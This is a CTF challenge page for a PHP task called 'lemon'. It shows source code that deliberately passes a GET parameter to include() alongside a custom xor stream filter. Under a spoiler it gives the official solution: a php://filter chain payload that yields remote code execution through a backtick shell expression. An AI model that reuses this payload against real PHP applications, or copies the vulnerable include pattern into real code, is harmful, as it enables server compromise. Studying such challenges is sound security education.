### Summary
RCE from nothing

### Info
[Source code](../tree/master/2019/php/lemon/)

```
<?php 
class xor_filter extends php_user_filter { 
    var $key; 

    function filter($in, $out, &$consumed, $closing) { 
        while ($bucket = stream_bucket_make_writeable($in)) { 
            $bucket->data ^= str_repeat($this->key, 1 + intval($bucket->datalen / 8)); 
            $consumed += $bucket->datalen; 
            stream_bucket_append($out, $bucket); 
        } 
        return PSFS_PASS_ON; 
    } 

    function onCreate() { 
        $this->key = substr($this->filtername, 4); 
        return strlen($this->key) == 8; 
    } 
} 

stream_filter_register("xor.*","xor_filter"); 
($_=@$_GET["🍋"]) ? @include($_."🍋") : highlight_file(__FILE__);
```

Solved: 0 / 32

* PHP filter chain from nothing

### Description
As claimed by OOO, CTF should be with [*Inclusivity*](https://www.oooverflow.io/philosophy.html#our-philosophy) (笑). Yes. Everyone without the knowledge (and computation resources or specialized tools) with be included for embarrassment. It may be a good idea to simple avoid these as they are not intended to be solved within the competition time frame anyway. Even worse, when you read the write-up, you found yourself look like Nick Young in Internet memes. We will see: 

### Official Solution
<details><summary>Spoiler alert</summary>

```
🍋=php://filter/zlib.deflate/convert.iconv.UTF-8%252fUTF-32LE/xor.??=`$_`;/resource=php://temp;/*h
```

* Yes that's the write-up. Study yourself.
</details>


### Write-ups
No One Plays